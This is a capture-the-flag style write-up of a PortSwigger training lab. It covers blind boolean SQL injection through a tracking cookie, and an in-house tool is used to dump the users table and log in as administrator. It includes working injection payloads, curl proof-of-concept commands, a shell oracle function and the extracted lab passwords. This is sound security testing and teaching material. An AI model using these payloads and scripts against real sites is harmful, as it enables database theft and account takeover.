# LAB-25 — PortSwigger Web Security Academy, blind injection with conditional responses

**Target** `https://0a590007032620a6822c15ac0051005f.web-security-academy.net/`, `Cookie: TrackingId=…`
**Lab** "Blind SQL injection with conditional responses"
**Objective** — "The application uses a tracking cookie for analytics, and performs a SQL
query containing the value of the submitted cookie. The results of the SQL query are not
returned, and no error messages are displayed. But the application includes a `Welcome back`
message in the page if the query returns any rows. […] You need to exploit the blind SQL
injection vulnerability to find out the password of the `administrator` user. To solve the
lab, log in as the `administrator` user."
Backend: **PostgreSQL 12.22**.
**Transcript** [`../transcripts/LAB-25-portswigger-blind-conditional.txt`](../transcripts/LAB-25-portswigger-blind-conditional.txt)
**Instance** ephemeral — Academy labs are torn down after a period of inactivity, so the
URL above no longer resolves. Everything below was captured while it was live.

A deliberate step backwards from [LAB-21](LAB-21.md) through [LAB-24](LAB-24.md). Those four
were UNION labs, where the query results come back in the page and the whole table arrives
in one request. This one returns nothing, shows no errors, and leaks a single bit per
request: **is the phrase `Welcome back` on the page or not**.

It is also the first Academy lab here that injects through a **cookie** rather than a query
parameter, and the first where the true and false pages are nearly the same size — so the
usual page-similarity heuristics have almost nothing to work with and the anchor string
does the work.

**No code changed for this lab.** Cookie injection and string-anchored boolean inference
are the paths [LAB-05](LAB-05.md) and [LAB-01](LAB-01.md) established locally; this is the
first time both have run together against a live third-party target.

## The injection point

The analytics cookie is concatenated into a query. Every response is HTTP 200 and the byte
counts barely move — the oracle is the phrase alone:

| Cookie | status | bytes | `Welcome back` |
| --- | --- | --- | --- |
| `TrackingId=HmvUojwZc6Khv7Mk` | 200 | 11539 | **present** |
| `TrackingId=HmvUojwZc6Khv7Mk'` | 200 | 11478 | absent |
| `TrackingId=HmvUojwZc6Khv7Mk' AND 1=1--` | 200 | 11539 | **present** |
| `TrackingId=HmvUojwZc6Khv7Mk' AND 1=2--` | 200 | 11478 | absent |

A 61-byte difference on an 11.5 KB page — 0.5%. A quote alone flips it to the false page,
which is the tell that the value is being parsed as SQL rather than looked up as a string.

Two things follow from that shape, and both are why this lab is worth having:

- **No error surface.** The broken-quote request is a 200, not a 500. Everything downstream
  of detection has to work off the phrase.
- **No size surface.** 11539 against 11478 is well inside the noise that a page-ratio
  comparison tolerates. Left to itself the comparison can still separate them, but pinning
  the oracle with `--string` removes the question entirely.

## The run

```sh
# 1. Detect through the cookie, fingerprint, read identity.
sqlex -u "https://…/" --cookie "TrackingId=HmvUojwZc6Khv7Mk" -t B -b \
      --flush-session --threads 8 --string 'Welcome back' \
      --banner --current-user --current-db

# 2. Read the credential table, warm session.
sqlex -u "https://…/" --cookie "TrackingId=HmvUojwZc6Khv7Mk" -b --threads 8 \
      --string 'Welcome back' -D public -T users -C 'username,password' --count --dump
```

`--string 'Welcome back'` is the only hint given, and it is the one the lab brief hands you
in plain English. No `--dbms`, no prefix/suffix, no `--level`.

## Result

```
[INFO] testing 'COOKIE' parameter 'TrackingId'
[SUCCESS] 'TrackingId' is vulnerable
  Backend  : PostgreSQL
  Technique: boolean-based blind
  Title    : AND boolean-based blind - WHERE or HAVING clause
  Payload  : ' AND 08843=8843-- wXyW
  Evidence : true/false pair differentiated by Page Content; 5 independent arithmetic conditions reproduced the split

[POC] curl -sS -k -i -H 'Cookie: TrackingId=HmvUojwZc6Khv7Mk'\'' AND 08843=8843-- wXyW' 'https://…/'

[INFO] banner: 'PostgreSQL 12.22 (Ubuntu 12.22-0ubuntu0.20.04.4) on x86_64-pc-linux-gnu, compiled by gcc (Ubuntu 9.4.0-1ubuntu1~20.04.2) 9.4.0, 64-bit'
[INFO] current user: 'peter'
[INFO] current database: 'public'

[STATS] 1036 requests in 122.6s
```

```
[INFO] table 'public.users' has 3 entries

[INFO] dumping table 'public.users' (3 rows)

+---------------+----------------------+
| username      | password             |
+---------------+----------------------+
| administrator | ayetzj7w8belm5v7b8mc |
| carlos        | zx04607ug5f3dml1z89r |
| wiener        | f8e7a8v9u2macj5kzg2w |
+---------------+----------------------+

[STATS] 669 requests in 113.1s
```

The detected case is **`Page Content`** — the phrase — not `Content Length` and not
`Page Ratio`. On this target that is the correct and only reliable discriminator, and it is
what `--string` selects.

### The PoC quoting is not a typo

```
-H 'Cookie: TrackingId=HmvUojwZc6Khv7Mk'\'' AND 08843=8843-- wXyW'
```

That `'\''` is a shell-escaped single quote inside a single-quoted argument — the standard
way to get a `'` into `sh` without switching quoting styles. The header that actually goes
on the wire is `Cookie: TrackingId=HmvUojwZc6Khv7Mk' AND 08843=8843-- wXyW`. The payload is
**not** percent-encoded, which is deliberate for cookie and header injection: a `%27` in a
`Cookie:` header is a literal `%27`, not a quote, and encoding it would silently disarm every
payload. [LAB-05](LAB-05.md) covers that decision; this is the first time it has mattered on
a live target.

## Ground truth

There is no UNION here and no second channel — the results genuinely never come back — so
the check cannot be "read it a different way". It is instead a hand-driven oracle using a
**different payload shape** from the one the tool used, asking closed questions:

```sh
B="https://<instance>.web-security-academy.net"; TID="HmvUojwZc6Khv7Mk"
ask() { curl -s -H "Cookie: TrackingId=${TID}' AND ($1)--" "$B/" | grep -c "Welcome back"; }

ask "(SELECT COUNT(*) FROM users)=3"                                                 # 1
ask "(SELECT LENGTH(password) FROM users WHERE username='administrator')=20"         # 1
ask "(SELECT LENGTH(password) FROM users WHERE username='administrator')=19"         # 0   control
ask "(SELECT password FROM users WHERE username='administrator')='ayetzj7w8belm5v7b8mc'"  # 1
ask "(SELECT password FROM users WHERE username='administrator')='ayetzj7w8belm5v7b8md'"  # 0   control
ask "(SELECT password FROM users WHERE username='carlos')='zx04607ug5f3dml1z89r'"    # 1
ask "(SELECT password FROM users WHERE username='wiener')='f8e7a8v9u2macj5kzg2w'"    # 1
```

Whole-string equality is the strongest single question a boolean oracle can be asked: it
confirms all twenty characters at once, and it cannot pass by accident. Each positive is
paired with a negative control differing by one character, so a target that answered *true*
to everything — the classic blind-injection false positive — would have been caught.

Row count and password length agree independently of the value itself.

The strongest check is the last one, and it is the lab's own: the server accepted the
password.

## Solving the lab

```sh
CSRF=$(curl -s -c c.txt "$B/login" | grep -oP 'name="csrf" value="\K[^"]+')
curl -s -b c.txt -c c.txt -d "csrf=$CSRF&username=administrator&password=ayetzj7w8belm5v7b8mc" "$B/login"
curl -s -b c.txt "$B/my-account"
```

```
Your username is: administrator
Congratulations, you solved the lab!
is-solved
```

The instance read `Not solved` before the run. Nothing was supplied from outside the tool
except the table and column names and the anchor phrase, all three of which the brief states.

## The local cross-check

The transcript also runs the local MySQL cookie endpoint, which has the same shape — cookie
parameter, string oracle, blind dump of a `users` table — against a database this repository
controls:

```sh
sqlex -u "http://127.0.0.1:8000/mysql/prefs" --cookie 'pid=1' -t B -b --flush-session \
      --threads 8 --string 'Gaming Mouse' -D shop -T users -C 'username,password' --count --dump
```

```
+---------------+-------------------+
| administrator | s3cr3t_adm1n_p4ss |
| carlos        | montoya           |
| nullneun      | g0ph3r_r0cks      |
| wiener        | peter             |
+---------------+-------------------+
[STATS] 624 requests in 3.3s
```

Those four rows are the ones [LAB-01](LAB-01.md) extracted through a **GET parameter** on
the same table, so the cookie path and the query-string path reach the same answer on a
target whose contents are known in advance. It also shows the anchor working on a different
phrase and a different back end.

## Cost

| Run | Requests | Time |
| --- | --- | --- |
| Detection + banner + user + schema (cold, remote) | 1,036 | 122.6s |
| `users` row count + 3 × 2 fields (warm, remote) | 669 | 113.1s |
| Local MySQL, same shape, 4 × 2 fields | 624 | 3.3s |
| **Remote total** | **1,705** | **3m 56s** |

Roughly 7 requests per second at `--threads 8` — latency-bound, and the lab absorbed it
without rate-limiting. The local run does nearly the same work in 3.3 seconds, which is the
whole difference: blind extraction is not slow because of the technique, it is slow because
every bit costs a round trip.

### What this costs against a UNION

[LAB-23](LAB-23.md) read a comparable table — 3 rows, `username` and `password`, ~20-character
values — off a UNION target in **one request** on top of detection. Here the same shape costs
**669**. That is the price of the results not being returned, and it is not a defect in
either approach; it is the reason `--union-dump` exists and the reason inference still has to.

| | LAB-23 (UNION) | LAB-25 (blind) |
| --- | --- | --- |
| Rows × columns | 3 × 2 | 3 × 2 |
| Requests to read them | 1 | 669 |
| Total run | 33 | 669 |

## What this lab added

No defects, and no features — the third lab in a row that needed neither. What it adds to the
suite is coverage that the local labs could assert but not prove:

- **Cookie injection against a live third-party target.** LAB-05 established the path and the
  no-percent-encoding rule locally; this is the first remote confirmation that it survives a
  real CDN and TLS front end.
- **A string-anchored oracle where nothing else works.** Every previous boolean lab here had a
  usable size or ratio difference. This one has a 0.5% size delta and no error surface, so
  `Page Content` is the only case that fires — and the run shows it firing.
- **A negative-control-verified blind extraction.** The whole-string-equality check with a
  one-character control is the cleanest confirmation in the directory that the extracted value
  is right rather than merely plausible.

## Why this lab is worth having

Four UNION labs in a row make a tool look faster than it is. This is the case UNION cannot
help with — no results in the response, no errors, one bit per request — and the tool solved
it with the flags it already had, at a cost that is honestly reported rather than hidden. The
comparison table above is the point: two techniques, the same three credential pairs, three
orders of magnitude apart, and the writeup says which is which.
